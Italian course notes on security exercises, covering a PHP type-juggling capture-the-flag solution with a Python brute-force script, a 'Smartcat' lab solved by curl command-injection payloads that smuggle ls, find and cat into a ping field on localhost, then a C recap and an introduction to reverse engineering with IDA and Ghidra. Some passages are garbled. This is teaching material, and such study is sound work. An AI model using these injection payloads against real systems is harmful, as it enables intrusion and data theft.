In generale, non possiamo fare altro che eseguire un’attenta crittoanalisi del codice, cercando di carpirne le debolezze (nota di margine; ‘+’ in PHP non è concatenazione delle stringhe, ma semplice segno di addizione; questo perché interviene la risoluzione dinamica dei tipi, spiegata sotto):

*BLOCCO 1*

Dopo aver aperto il file *flag.php* una volta sola (*require\_once*, se esiste già non lo apre ancora), non si fa variabile \$\_. Quando si avvia l’applicazione, \$\_ può avere tre valori: nullo, lettera, “pass”. altro che controllare se il valore contenuto nel parametro di richiesta GET "pass" viene assegnato nella *BLOCCO 2*

Qui la situazione è un po' più complessa e dobbiamo capire cosa sta succedendo.

- \$\_, la password che abbiamo fornito;

Sono coinvolte due variabili:

- \$uuuu: è data dal parametro HTTP\_USER\_AGENT attraverso la variabile globale \$\_SERVER.

Approfondimenti:

- La header di una User-Agent Request è una stringa caratteristica che consente ai server e ai peer della rete di identificare l’applicazione, il sistema operativo, il fornitore e/o la versione dell’agente utente richiedente.
- La variabile \$\_SERVER è un array contenente informazioni quali intestazioni, percorsi e posizioni di script. Gli elementi di questo array sono create dal server web.

Dopo aver preso lo user agent, si controlla se la somma in MD5 tra \$\_ e il primo elemento di \$\_ sia pari a \$uuuu. Per esempio, vediamo che forma ha una MD5 (usando lo stesso tester PHP di prima):

```
$tmp = MD5("a");
echo $tmp;
```

Il risultato è:

*0cc175b9c0f1b6a831c399e269772661*

Se cerchiamo di sommare un carattere, come accade nel seguente codice:

```
$tmp2 = $tmp + "a";
echo $tmp2;
```

Il risultato è: *0*

Ok, questo è sospetto: questo codice richiama caratteristiche tipiche del "type juggling" (letteralmente “giocoleria/destrezza dei tipi”) https://www.php.net/manual/en/language.types.type-juggling.php (PHP non richiede la definizione esplicita del tipo nella dichiarazione delle variabili. In questo caso, il tipo di una variabile è determinato dal valore che essa memorizza. Se cioè alla variabile *\$var* viene assegnata una stringa, allora *\$var* è di tipo stringa. Se in seguito viene assegnato un valore int a *\$var*, questa sarà di tipo

```
int)
```

Il confronto è tra l'aggiunta dell'MD5 della password e della prima lettera della password con l'MD5 del campo contenuto nell'interprete. In questo caso stiamo sfruttando strani comportamenti di PHP e questo confronto restituisce *True* in diverse condizioni, ad esempio:

*MD5("a") + "a" == Md5("a")* è True.

Il secondo controllo viene superato solo se il primo carattere di *pass* è uguale al primo carattere di *pass* concatenato con la flag.

*BLOCCO 3*

Nell'ultimo blocco si controlla se il primo carattere è uguale all'MD5 della somma della stringa tra il primo carattere della password e la flag della stringa.

Gli indizi che abbiamo fino ad ora sono:

- Deve esserci almeno una password che ci garantisce l'autenticazione;
- Solo il primo carattere di questa password è importante, in quanto usato sia nel secondo che nel terzo blocco if.

Se tutto questo non andasse a buon fine, viene mostrato un file con una sintassi evidenziata nella pagina attiva (cioè un file PHP, evidentemente di errore), tramite la funzione *highlight\_file*.

Sapendo come funziona il type juggling, basterà provare

![Image on page 97, not described yet](images/62771141dd9e.webp)

ogni possibile tipo di carattere e dovremmo riuscire ad entrare correttamente.

Dato che ci serve un carattere solo, proviamo ad eseguire una generica bruteforce. Quelli dello SPRITZ usano il seguente codice (che utilizza il modulo *requests* e letteralmente esegue una richiesta prendendo il carattere i-esimo e provando tutte le combo tra *pass* e *User-Agent*):

Io utilizzo questo codice (bruteforce completa tra lettere/numeri/punteggiatura e prendendo il link dell’esercizio, effettua un bruteforce sulla stringa di carattere e UA, in modo simile a prima): *import requests* *import string* *alphabet = string.ascii\_letters + string.digits + string.punctuation* *for character in alphabet:* *r = requests.get(f"http://localhost:124/?pass={character}", headers={"User-Agent": character})* *print(r.text)*

Si può notare che uno dei primi tentativi restituisce correttamente la flag:

![Image on page 97, not described yet](images/2066040bf3c2.webp)

4) Smartcat1: Testo, Aiuti e Soluzione

Testo

*Damn it, that stupid smart cat litter is broken again*

*Now only the debug interface is available here and this stupid thing only permits one ping to be sent!* *I know my contract number is stored somewhere on that interface, but I can't find it and this is the only* *available page! Please have a look and get this info for me!*

*FYI (For Your Information, acronym) No need to bruteforce anything there. If you do you will be banned* *permanently.*

*We suggest using "curl" for communicating with the host.*

*Start the server with:* *docker-compose up*

Aiuto:

1) The app allows to ping a specific IP.

This might be a bash command .. so, can we find a way to insert a *ls* command inside? After all, today we talk about the injection.

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *smartcat*):

- *chmod -R +rx ./*
- *sudo dockerd* (In una finestra di terminale a parte da quella dei comandi successivi; basta farlo una volta e occorre lasciare la finestra aperta)
- *sudo docker-compose up*
- Connettersi all’indirizzo *http://127.0.0.1:8090/*

Soluzione

L'APP consente di eseguire il ping di un determinato IP. Tuttavia, è necessario trovare alcune informazioni nell'host. Ad esempio, se si esegue il ping dell'host locale, l'interfaccia stampa:

![Image on page 98, not described yet](images/0d5777326a40.webp)

La situazione non cambia anche pingando altri link generici; sempre un pacchetto ricevuto e basta. Dobbiamo trovare un modo per ispezionare l'host: una possibile intuizione è che non è stato implementato alcun sanificatore di input.

L'idea è quella di eseguire un ping e poi un nuovo comando, come ad esempio ls, senza inserire caratteri errati se, nel caso, il sanificatore è implementato.

Il suggerimento è di usare *curl* (trasferimento di dati usando vari protocolli di rete in linea di comando). Per esempio, proviamo a replicare il precedente messaggio:

![Image on page 98, not described yet](images/c3e6d9c84e2b.webp)

Con questa riga possiamo ottenere lo stesso risultato riportato sopra, ma da linea di comando:

![Image on page 99, not described yet](images/0b4341b4d237.webp)

Dato che ci suggeriscono di giocare con *curl*, allora possiamo pensare di effettuare qualche iniezione all’interno del link e, magari, arrivare ad una OS/Directory Injection o qualcosa di simile.

Proviamo ad inserire *ls;* per poterlo fare all’interno di un link, inseriamo un escape, premettendo a *ls* alcuni caratteri, come ad esempio *0x0a*:

![Image on page 99, not described yet](images/1008c051f94f.webp)

L’output, oltre al pezzo di prima, evidenzia una chiara Directory Injection:

![Image on page 99, not described yet](images/4f45c8346da9.webp)

Ha funzionato. Ora il percorso corrente su cui è in esecuzione l'applicazione contiene due elementi:

- Index.py: un file python;
- there: una cartella.

Possiamo provare a esplorare la cartella "there":

*curl "http://127.0.0.1:8090" -X POST --data "dest=127.0.0.10%0als there"*

![Image on page 99, not described yet](images/8939e4517fb5.webp)

Come si vede, non funziona; lo spazio viene sanificato e quindi riceviamo un messaggio di "carattere errato in dest" (lo stesso se si usa %20). Abbiamo bisogno di un modo per ispezionare la cartella senza usare il carattere spazio.

Viene sanificato anche il tab (se per esempio si inserisse il messaggio e *\\t* ce ne si accorge).

Possiamo usare *find*, che cerca file in una gerarchia di cartelle e sottocartelle. Questo risulta particolarmente utile nel caso in cui si abbia a che fare con tante sottocartelle. Infatti, come si vede sotto:

*curl "http://127.0.0.1:8090" -X POST --data "dest=127.0.0.10%0afind"*

![Image on page 100, not described yet](images/c5bddda66c59.webp)

Ottimo! Ora, andiamo ad eseguire un *cat* lungo tutto il percorso e otteniamo correttamente la flag stampata (in modo intelligente/*smart* usando *cat*, come in effetti è il nome dello stesso esercizio”: *curl "http://127.0.0.1:8090" -X POST --data* *"dest=127.0.0.10%0acat\<there/is/your/flag/or/maybe/not/what/do/you/think/really/please/tell/me/* *seriously/though/here/is/the/flag"*

![Image on page 100, not described yet](images/5e19aec406d0.webp)

l

Come si vede, si ottiene correttamente la flag.

24/11/2022: Breakup - C Recap

C è stato sviluppato da Dennis Ritchie nel 1972 ed è un linguaggio di programmazione strutturato. Il C supporta funzioni che consentono una facile manutenibilità del codice, suddividendo i file di grandi dimensioni in moduli più piccoli.

I file specificati nella sezione *include* sono chiamati file di intestazione/*header*.

Si tratta di file precompilati che hanno alcune funzioni definite al loro interno. Possiamo chiamare queste funzioni nel nostro programma fornendo dei parametri.

- Il file di intestazione ha un'estensione *.h*, che sono file precompilati
- Il file sorgente *C* ha un'estensione *.c*

La funzione *main* è il punto di ingresso di un programma. Quando viene eseguito un file, il punto di partenza è la funzione main e il successivo flusso/flow di esecuzione è una scelta del programmatore. Ci possono essere o meno altre funzioni scritte dall'utente in un programma. La funzione *main* è obbligatoria per qualsiasi programma C (normalmente, c’è una funzione *start* che è quella da cui il programma effettivamente parte).

Per eseguire un programma, crearne uno e poi:

- Salvarlo
- Compilare il programma: *gcc main.c -o output*

Questo genererà un file eseguibile

- Eseguire il programma (in realtà verrà eseguito *l'exe* creato dalla compilazione verrà eseguito e non il file .c)
- In diversi compilatori abbiamo diverse opzioni per la compilazione e l'esecuzione.

Forniamo solo i concetti.

Un esempio molto semplice di programma:

Un *return 0* significa che il programma è stato eseguito con successo e che ha fatto

![Image on page 101, not described yet](images/11ea78de753d.webp)

ciò che si proponeva di fare.

Per compilare (una volta scritto e salvato il programma):

- Usare un IDE come VS Code/CodeBlocks, etc.
- Usare il terminale con *gcc*
- Il programma viene eseguito *gcc file.c -o file*
- Di fatto si esegue il programma e generato il file oggetto, che verrà eseguito
- Si esegue con .*/file*

I commenti sono così dettagliati:

- // (doppio slash) a linea singola
- /\* … \*/ (commenti multilinea)

I tipi di dato sono distinti tra:

- Tipi di dati primitivi
- int, float, double, char
- Tipi di dati aggregati
- Gli array rientrano in questa categoria e sono definiti in questo modo essendo in porzioni contigue della memoria; sono vulnerabili dato che è possibile accedere tutta la memoria oppure fare in modo di mandarla *out of bounds*
- Gli array possono contenere collezioni di dati int, float o char o double
- Tipi di dati definiti dall'utente
- Strutture ed enum rientrano in questa categoria

Le variabili sono dati che continuano a cambiare. Esse seguono:

- Una dichiarazione *int a;*

```
-  Una definizione  a=10;
-  Utilizzo  a=a+1;
```

Hanno anche alcune regole per il nome:

- Non deve essere una parola riservata come int ecc.
- Deve iniziare con una lettera o un trattino basso(\_)
- Può contenere lettere, numeri o trattino basso.
- Non sono ammessi altri caratteri speciali incluso lo spazio

Quindi: AA e aa sono diversi.

- I nomi delle variabili sono sensibili alle maiuscole e alle minuscole case sensitive

Per l’input e l’output si dettagliano queste funzioni:

*Input*

```
- scanf("%d",&a);
```

- Ottiene un valore intero dall'utente e lo memorizza con il nome "a". con il nome "a". Si ferma agli spazi bianchi. Non controlla i limiti dell’array ed è possibile inserire un input di dimensione infinita.
- gets(char \*str) legge una riga da stdin e la memorizza nella stringa puntata da str. Non controlla i limiti dell’array ed è possibile inserire un input di dimensione infinita.

*Output*

- *printf("%d",a)* stampa sullo schermo il valore presente nella variabile a
- *puts(const char \*str)* scrive una stringa su stdout, ma senza includere il carattere nullo.

Dettagliamo i cosiddetti *placeholders*:

- *%f, %g*: placeholders for a float or double value
- *%d*: placeholder for a decimal value (for printing char, short, int values)
- *%u*: placeholder for an unsigned decimal
- *%c:* placeholder for a single character
- *%s:* placeholder for a string value
- *%p*: placeholder to print an address value

Per stampare valori di tipo long è necessario utilizzare il prefisso “l”:

- *%lu:* print an unsigned long value
- *%lld*: print a long value

Placeholders per rappresentazioni numeriche specifiche

- *%x*: print value in hexadecimal (base 16)

Sappiamo, direi, le iterazioni come funzionano. Classici cicli *for* (incrementazione automatica) e cicli *while* (incrementazione manuale), con una condizione che sussiste per la loro applicazione. Esistono anche nella loro variante *do while*, quindi si esegue il codice e alla fine del blocco si inserisce la condizione da usare e valutare. Di fatto, il while viene eseguito almeno una volta per far valere la condizione del ciclo.

![Image on page 102, not described yet](images/e377f976936b.webp)

![Image on page 102, not described yet](images/ffc9eb829a88.webp)

![Image on page 102, not described yet](images/7de6a078cf70.webp)

Similmente, gli statement condizionali si hanno con gli *if* (quindi, se vale una condizione) – *else* (altrimenti, vale un’altra cosa, non serve va messo l’else) oppure con i blocchi *switch*, quindi considerando una serie di 102 casi su una variabile/condizione (se x=1, allora “”, se x=2, allora “, ecc.).

In questo caso specifico, vengono esaminati tutti i casi; se nessuno corrisponde, si usa il caso *default*. Diamo l’esempio di tutti gli operatori:

- Aritmetici (+,-,\*,/,%)
- Relazionali (\<,\>,\<=,\>=,==,!=)
- Logici (&&,\|\|,!)
- Bitwise (Elemento per elemento) (&,\|)
- Assegnazione (=)
- Assegnazione composta (+=,\*=,-=,/=,%=,&=,\|=)
- Shift (right shift \>\>, left shift \<\<)

La *procedura* è una funzione il cui tipo di ritorno è void. A differenza di Python, vanno sempre dichiarate, eventualmente con una serie di parametri utili.

Le *funzioni* hanno tipi di ritorno int, char, double, float o anche struct e array

- Il tipo di ritorno è il tipo di dati del valore che viene restituito al punto chiamante dopo l'esecuzione della funzione chiamata.

Esse normalmente hanno una *firma* (nome metodo ed eventuali parametri) e vengono chiamate (quindi invocate) scrivendo nome della funzione e lista dei suoi parametri.

Un esempio di struttura di funzione e di funzione vera e propria:

![Image on page 103, not described yet](images/43cf5f70fd57.webp)

![Image on page 103, not described yet](images/28aa6a42bc4e.webp)

In questo contesto, abbiamo che:

- I parametri attuali sono quelli usati dalla chiamata di una funzione (il valore è conosciuto) - I parametri formali sono quelli usati nella definizione e dichiarazione della funzione (il valore è sconosciuto)

Successivamente, Gli array rientrano nel tipo di dati aggregati (con più di 1).

Gli *array* sono raccolte di dati che appartengono allo stesso tipo di dati e raccolte di dati omogenei dati omogenei. Si ricordi sempre di usare le funzioni appropriate per controllare le stringhe/array; anche se uguali, controlla direttamente la memoria e se sono strutture/porzioni diverse, dice che sono diversi.

- Gli elementi dell'array possono essere consultati in base alla loro posizione nell'array chiamata indice - L'ultimo indice di un array è nnnnnn − 1 dove nnnnnn è il numero di elementi di un array
- L'indice dell'array inizia con zero
- iiiiii aa\[5\] è un array che memorizza 5 numeri interi
- aa\[0\] è il primo elemento mentre aa\[4\] è il quinto elemento
- ffffffffff aa\[5\]\[5\] è un array bidimensionale. Può memorizzare 5x5 = 25 numeri in virgola mobile
- Possiamo anche avere array con più di una dimensione
- I limiti sono da aa\[0\]\[0\] a aa\[4\]\[4\]

```
Le stringhe sono array di caratteri -- char c[] = "stringa c";
```

- *strlen(str)* - Per trovare la lunghezza della stringa str
- *strrev(str)* - Inverte la stringa str come rts
- *strcat(str1,str2)* - Aggiunge str2 a str1 e restituisce str1.
- *strcpy(st1,st2) -* Copia il contenuto di st2 in st1
- *strcmp(s1,s2) -* Confronta le due stringhe s1 e s2
- *strcmpi(s1,s2) -* Confronto insensibile alle maiuscole e alle minuscole delle stringhe

Le *strutture* sono tipi di dati definiti dall'utente. È un insieme di dati eterogenei.

Possono contenere dati di tipo intero, float, double o carattere.

Possiamo anche avere array di strutture; esse sono costituite da membri, liberamente accessibili invocando la specifica struttura. I membri sono accessibili con l’operatore punto.

Segue un esempio:

![Image on page 104, not described yet](images/7134e4969c57.webp)

![Image on page 104, not described yet](images/aa94304e7b12.webp)

Il *puntatore* è una variabile speciale che memorizza indirizzo di un'altra variabile

- Gli indirizzi sono numeri interi. Quindi il puntatore memorizza dati interi
- Dimensione del puntatore = dimensione dell'intero
- Il puntatore che memorizza l'indirizzo di una variabile è chiamato puntatore a numeri interi ed è dichiarato come int \*ip;

Puntatori che memorizzano l'indirizzo di un double, di un carattere e di un float sono chiamati rispettivamente:

- char \*cp
- float \*fp
- double \*dp;
- Assegnazione del valore a un puntatore

```
int *ip = &a; //a è un int già dichiarato
```

Esempi: *int a;*

```
a=10;
int *ip;
ip = &a; //ip memorizza l’indirizzo di “a” (per esempio, 1000)
```

*ip : recupera 1000* *\*ip : recupera il valore puntato da “ip”, quindi 10, in quanto “ip” punta all’indirizzo (&) di “a”*

L’operatore *\** (stella/star) viene definito operatore di dereferenziazione, in quanto stiamo ottenendo il contenuto di un certo indirizzo in memoria.

Chiamare una funzione passando dei puntatori come parametri (l'indirizzo delle variabili viene passato invece delle variabili).

```
int a=1; fun(&a);  void fun(int *x) { defn; }
```

Qui fun(a) è una chiamata per valore.

Qualsiasi modifica effettuata all'interno della funzione è locale ad essa e non avrà effetto al di fuori della funzione.

Esempio di *call by value – chiamata per valore*:

![Image on page 105, not described yet](images/efe8b7f6ede3.webp)

Chiamare una funzione passando dei puntatori come parametri (l'indirizzo delle variabili viene passato invece delle variabili). Questa è la chiamata per riferimento:

```
int a=1; fun(&a); void fun(int *x) { defn; }
```

Qualsiasi modifica apportata alla variabile *a* avrà anche effetto al di fuori della funzione.

Esempio di programma con chiamata per riferimento:

![Image on page 105, not described yet](images/41fa118c0563.webp)

- Chiamata per valore =\> copia del valore della variabile in un'altra variabile. Quindi qualsiasi modifica apportata nella copia non influirà sulla posizione originale.
- Chiamata per riferimento =\> creazione di un collegamento per il alla posizione originale. Poiché l'indirizzo indirizzo è lo stesso, le modifiche al parametro faranno riferimento alla posizione originale e il valore sarà sovrascritto

Un esempio di programmi in C con esercizi: https://www.w3resource.com/c-programming-exercises/

## Lezione 11 -  Intro to Reverse Engineering (Pier Paolo Tricomi)

Ben più interessante del C è la parte del *reverse engineering*, cioè un processo o un metodo attraverso il quale si cerca di capire, attraverso un ragionamento deduttivo, come un dispositivo, un processo, un sistema o un pezzo di software realizzato in precedenza svolga un compito con una conoscenza molto limitata (o addirittura nulla) di come lo faccia esattamente. È essenzialmente il processo di apertura o dissezione di un sistema per vedere come funziona, al fine di duplicarlo o migliorarlo. A seconda del sistema in esame e delle tecnologie impiegate, le conoscenze acquisite durante il reverse engineering possono essere utili per riutilizzare oggetti obsoleti, effettuare analisi di sicurezza o imparare come funziona qualcosa. Questo viene fatto:

- In assenza o con scarsa documentazione
- Cercando di capire il funzionamento di piattaforme proprietarie
- Testare la sicurezza di un sistema
- Curiosità

In generale, il reverse engineering viene usato per esempio per fare patch delle licenze e viene spesso usato per i giochi/programmi; le crack sono generalmente eseguite in questo modo

Nelle reversing challenges è necessario capire come funziona un programma, ma non si dispone del suo codice sorgente. In genere si deve invertire un algoritmo per ottenere la flag.

La maggior parte delle volte, la soluzione di una sfida richiede un po' di tempo, ma è semplice.

Questo a meno che non si abbia a che fare con del codice offuscato:

![Image on page 106, not described yet](images/eeaf37d468a0.webp)

Legalmente, siamo in un territorio strano, dato che non si ha una chiara regolamentazione su come si deve agire per ogni caso. Prendiamo il caso della compilazione di un software:

![Image on page 106, not described yet](images/6cdfdc649296.webp)

e del successivo reversing:

![Image on page 106, not described yet](images/7b623f205566.webp)

In realtà, si passa dall’avere le istruzioni in binario ad averle tradotte in linguaggio macchina e successivamente interpretate per capire il linguaggio di programmazione utilizzato.

Perché è importante? Non sempre si ha accesso al codice sorgente e si cerca di analizzare le vulnerabilità del codice, capirne le proprietà, si cerca di invertire l’algoritmo… cose di questo tipo.

Nel ciclo di vita di esecuzione di un programma, come tra l’altro visibile dalla successiva immagine, nel passaggio da compilazione (codice sorgente tradotto in codice oggetto) al linking (mettere insieme il codice 106 oggetto, aggiungere le librerie) e la successiva esecuzione, si può avere perdita di informazione ad alto livello (*high-level information loss*), potenzialmente utile e/o pericolosa in un programma.

![Image on page 107, not described yet](images/7e716b5b71ac.webp)

Gli eseguibili stessi hanno solitamente un formato che dipende dal sistema operativo specifico, normalmente usato per la stessa serie di programmi e/o librerie, con specifici import per librerie dinamiche e metodi di caricamento appositi (indirizzo fisso, rilocazione casuale e specifica caso per caso, indipendente dalla posizione, ecc.).

In informatica, il formato *Executable and Linkable Format (ELF*, precedentemente denominato Extensible Linking Format) è un formato di file standard comune per file eseguibili, codice oggetto, librerie condivise e core dump. Pubblicato per la prima volta nelle specifiche per l'interfaccia binaria dell'applicazione (ABI) della versione del sistema operativo Unix denominata System V Release 4 (SVR4), e successivamente nel Tool Interface Standard, è stato rapidamente accettato da diversi fornitori di sistemi Unix. Nel 1999, è stato scelto come formato di file binari standard per Unix e sistemi Unix-like su processori x86 dal progetto 86open.

Il formato ELF è flessibile, estensibile e multipiattaforma. Ad esempio, supporta diverse endianness (operazioni sui byte) e dimensioni di indirizzo, in modo da non escludere alcuna particolare unità di elaborazione centrale (CPU) o architettura di set di istruzioni. Inoltre, gli header dei programmi descrivono segmenti di memoria accessibili e gli header di sezione descrivono le sezioni e come caricarle in segmenti, supportando la rilocazione (il processo di assegnazione degli indirizzi di carico per il codice e i dati in funzione della posizione di un programma e la regolazione del codice e dei dati per riflettere gli indirizzi assegnati). Ciò gli ha permesso di essere adottato da molti sistemi operativi diversi su molte piattaforme hardware diverse.

In generale, questo viene usato nelle challenge, altrimenti avremmo PE per Windows oppure Mach-O per macOS. CI sono singole sessioni mappate nella memoria, con formati .txt, .data, .bss.

Il caricamento dipende dal programma e dalla modalità di caricamento degli indirizzi.

L’analisi statica (senza eseguire il codice) serve a capire come funziona e darne un’interpretazione simbolica ed astratta, mentre l’analisi dinamica (esegue il codice) serve a debuggare e comprendere come dinamicamente vengono caricati strumenti e librerie binarie.

In questo contesto, alcune indicazioni sugli strumenti e tecniche utilizzate:

- Il *disassembler*, programma che traduce il linguaggio macchina al linguaggio assembly (quindi, fa l’opposto di ciò che fa l’assembler)

![Image on page 108, not described yet](images/c777ea2812d1.webp)

Alcuni esempi di disassembler da noi usati:

1. IDA, con una GUI e una versione Pro disponibile, noi usiamo la versione free al link: a. https://www.hex-rays.com/ida-free/\#download

- Attenzione Su Ubuntu potrebbe esserci un errore del tipo:

![Image on page 108, not described yet](images/728829f8f2c8.webp)

La soluzione si ha con *sudo apt-get install libxcb-xinerama0*

2. Radare2, con una CLI (Command Line Interface) disponibile su GitHub: a. https://github.com/radareorg/radare2 b. oppure una versione GUI (Graphical User Interface) qui: c. https://github.com/rizinorg/cutter/releases

3. Ghidra, strumento open source di reversing creato dalla NSA (National Security Agency), che richiede una versione specifica di Java \[alla scrittura del file Java17\] per funzionare (non lo farà altrimenti):

a. https://ghidra-sre.org/ b. Installazione con https://ap3x.github.io/posts/how-to-install-ghidra/

4. Altri ancora (volendo) Binary Ninja, Objdump, etc.

Un *hex editor*/editor esadecimale, che ispeziona i formati di file, controlla l’esecuzione dei programmi e le loro versioni, modificandoli (*patch*) e cambia contenuto dei file.

Qui vengono suggeriti diversi strumenti, come: *bless, hexedit, biew,* etc.

- Altri strumenti:
- Informazioni sugli eseguibili file, readelf, PEview, etc.
- Comandi utili strings, ptrace, ltrace, etc.
- Debugger gdb, WinDbg, OllyDbg, Immunity Debugger, qira
- Decompilatori/decompilers è un programma per computer che traduce un file eseguibile in un file sorgente di alto livello che può essere ricompilato con successo. Fa quindi l'opposto di un tipico compilatore, che traduce un linguaggio di alto livello in un linguaggio di basso livello. I decompilatori di solito non sono in grado di ricostruire perfettamente il codice sorgente originale e quindi spesso producono codice offuscato.
- Solitamente questi ultimi falliscono in vari casi
- Sono un problema indecidibile (non sempre funziona)
- Funzionano a basso livello

Il codice macchina x86-64 è il linguaggio nativo dei processori della maggior parte dei computer desktop e portatili. Il linguaggio assembly x86-64 è una versione leggibile dall'uomo di questo codice macchina.

A noi interessa analizzare i processi e come questi siano composti.

Infatti, nel main() (in cima allo *stack/*pila di esecuzione) sussistono diversi dati:

- Il codice testuale
- Importazioni di codice
- Dati a sola lettura/read-only
- Dati interni e moduli importati
- Dati inizializzati a zero

![Image on page 109, not described yet](images/ad34288aa9cc.webp)

Nell’architettura x86\_64, abbiamo diversi registri:

- Uno per l’istruzione corrente (instruction pointer)
- Uno per lo stack e capire le operazioni di push/pop sui dati (stack pointer)
- Uno per puntare a dati qualsiasi che sono già stati precedentemente sullo stack (base pointer) - 16 Registri general-purpose (generali, usati sia per architettura a 32-64 bit), i quali memorizzano sia dati che indirizzi

![Image on page 109, not described yet](images/ed1f9b6db6c3.webp)

Attenzione che distinguiamo le operazioni sui singoli indirizzo, quindi 16/2 byte, 32/4 byte, 64/8 byte.

Diamo anche una serie di istruzioni macchina:

- *MOV \<dst\>, \<src\>*
- Copia \<src\> in \<dst\>

![Image on page 109, not described yet](images/03e3667b2da6.webp)

- *LEA \<dst\>, \<src\>*
- Carica l’indirizzo effettivo/Load Effective Address di \<src\> in \<dst\>, usato per accedere 109 elementi in buffer o array o per eseguire semplici operazioni matematiche

![Image on page 110, not described yet](images/4e645c058ce7.webp)

- *PUSH \<src\>*
- Decrementa RSP (Register Stack Pointer) e mette \<src\> nello stack

![Image on page 110, not described yet](images/477bdb394d58.webp)

- *POP \<dst\>*
- \<dst\> prende il valore sulla cima dello stack e RSP viene incrementato

![Image on page 110, not described yet](images/574bc2ee0471.webp)

Similmente, si possono usare insieme PUSH e POP, ottenendo un effetto

![Image on page 110, not described yet](images/8edd0701d178.webp)

simile ad una MOV:

Altre istruzioni ancora:

- *ADD \<dst\>, \<src\>*
- Esegue \<dst\> += \<src\>

![Image on page 110, not described yet](images/5e373fc5d8f6.webp)

- *SUB \<dst\>, \<src\>*
- Esegue \<dst\> -= \<src\>

![Image on page 111, not described yet](images/ee5f538668e9.webp)

Le istruzioni x86 possono modificare un registro speciale chiamato *FLAGS*, che contengono flag ad 1-bit (es. OF, SF, ZF, AF, PF, CF). Flag speciali sono:

- ZF, Zero Flag (impostata se il risultato dell’ultima operazione era zero)
- SF, Sign Flag (impostata se il risultato dell’ultima operazione era negativo)

![Image on page 111, not described yet](images/b93a5872ec60.webp)

- *CMP \<dst\>, \<src\>*
- Compara (CMP, Compare)
- Performa una sottrazione (SUB) ma butta via il risultato
- Serve ad impostare le flag

![Image on page 111, not described yet](images/c397d28f7487.webp)

- *JMP \<dst\>*
- Permette di saltare a \<dst\>

![Image on page 111, not described yet](images/dec7dba6e27b.webp)

- *Jxx \<dst\>*
- Salto condizionato, usato per controllare il flusso di un programma

![Image on page 111, not described yet](images/6d140173cd35.webp)

Diversi altri al link: http://unixwiz.net/techtips/x86-jumps.html

![Image on page 112, not described yet](images/b37696b8cc19.webp)

![Image on page 112, not described yet](images/fc4927fb47e2.webp)

- *XOR \<dst\>, \<src\>*
- Esegue uno XOR tra \<dst\> e \<src\>

![Image on page 112, not described yet](images/4047cac57efd.webp)

- *CALL \<dst\>*
- Chiara una subroutine/sottoprocedura

![Image on page 113, not described yet](images/7621e6911c7d.webp)

- *RET*
- Ritorna da una subroutine

![Image on page 113, not described yet](images/699ffa78a6d3.webp)

I parametri delle funzioni, nell’architettura x86 seguono alcune convenzioni; alcune volte sono passati nei registri e altre nello stack. Ritorna un valore solitamente nei registri RAX/EAX.

Per questo motivo, viene consigliato di dare un’occhiata al link: https://en.wikipedia.org/wiki/X86\_calling\_conventions

Io consiglio anche: https://ctf101.org/reverse-engineering/what-is-assembly-machine-code/

Nell’architettura SystemV AMD64, segue una convenzione:

![Image on page 113, not described yet](images/947eaca0b0f4.webp)

- Imposta il frame dello stack - Imposta gli argomenti spostando nei registri i giusti contenuti
- Chiama le funzioni - Controlla il risultato delle funzioni
- Ripristina lo stato del vecchio stack

Concludendo, un’istruzione a byte singolo che non fa nulla (ma nella pratica utile nel patching, in particolare per rimuovere *CALL*, *CMP*, etc.). Questa è l’istruzione *NOP*.

Viene fornita assieme alle challenge di questa lezione, una demo.

Dato che, come sempre, per pigrizia, fanno fatica a scrivere uno straccio di indicazione su cosa fare e come fare, dettaglierò testualmente l’idea.

Nello specifico, viene data un’idea su come funziona IDA, ricordando essere stata citata prima e disponibile al link: https://www.hex-rays.com/ida-free/\#download

- Si va dunque ad installare IDA
- Si apre IDA e si seleziona il file “hello\_world0” (senza estensione) presenta nella cartella “Demo”. Se non dovesse essere visibile, assicurarsi di selezionare tutti i file (\*) nella schermata di selezione - Attenzione, prima di aprire il file, di dare tutte le proprietà di modifica sul file che si vuole aprire con IDA. Quindi, si può cliccare “Proprietà” tramite tasto destro sul file e selezionare “Permettere l’esecuzione del file come programma/Allow executing file as program” (o comunque, cliccare su “Eseguibile”) in questo modo o, come già visto in altri casi, usare *chmod* come ad esempio con *chmod -R +rx ./*
- Viene aperto il file e viene chiesto se interpretare il file come file binario oppure come ELF64. Normalmente, si seleziona ELF64 for x86\_64 e si preme OK senza problemi
- Viene quindi elaborato il file e mostrato il codice assembly e la lista delle funzioni chiamate a livello di interfaccia, come segue:

![Image on page 114, not described yet](images/7ba5c8050250.webp)

Si noti che, premendo la barra spaziatrice un po’ di volte, cambia la modalità di visualizzazione dell’Assembly, che può essere utile.

- Essendosi assicurati che cambiare i permessi di esecuzione come sopra al file, si entra nella cartella che lo contiene (in questo caso, la cartella “Demo” per il file “hello\_world0”) e si esegue il file:
- *./hello\_world0 (quindi, ./ e nome file)*
- Ecco dove interviene IDA: capire, dato che da linea di comando non si intuisce molto, come funziona effettivamente il programma. Viene suggerito, sulla lista delle funzioni a lato, di cliccare su *\_start*, che è il vero punto di caricamento del programma (in questo caso, scritto in C).

Vediamo anche il *main*, cercando di capire cosa il programma chiama, quali salti fa, etc.

Quando delle funzioni hanno un underscore davanti, normalmente stiamo chiamando delle funzioni esterne. Come si vede da sotto, qui si stanno chiamando alcune funzioni:

- puts, printf, gets, etc.

![Image on page 115, not described yet](images/d7fc88325ac1.webp)

Per esempio, il main() esegue queste cose:

- inizia con *push rbp* - *mov rbp, rsp* (classica convenzione dei programmi in chiamata)
- il programma chiama la funzione *\_puts* (scrive nello std output qualcosa nello stream, cosa che nel contesto dell’esercizio intende scrivere l’output su terminale ad esempio “Wrong Password” - prende l’input da parte dell’utente con la funzione *\_gets* usando dei parametri
- stampa l’output con la *\_printf* formattando l’input
- vediamo il risultato salvato in “rsi” di “rax” e utilizza, sulla base della stringa (evidentemente, la password corretta, cioè “luca123”, una funzione *\_strncmp* per confrontare le stringhe e mette la flag 0 se le stringhe sono uguali e ci porta alla funzione “print\_flag”

Ecco che il programma demo serve per capire un po’ il funzionamento di queste cose.

Una funzione suggerita per risolvere le challenge di questa lezione è *strings*.

Infatti, scrivendo per esempio *strings (nome del file binario)* *strings hello\_world\_0* viene stampata la lista di tutte le stringhe leggibili che trova.

Questo è utile perché, come si vede, alcune volte la flag è letteralmente in chiaro:

![Image on page 115, not described yet](images/709fc1dc1d64.webp)

Per gli esercizi:

Ex 1 : Can you guess the pin?

Ex 2: "One of our employees has locked himself out of his account. can you help 'john galt' recover his password? And no snooping around his emails you hear.”

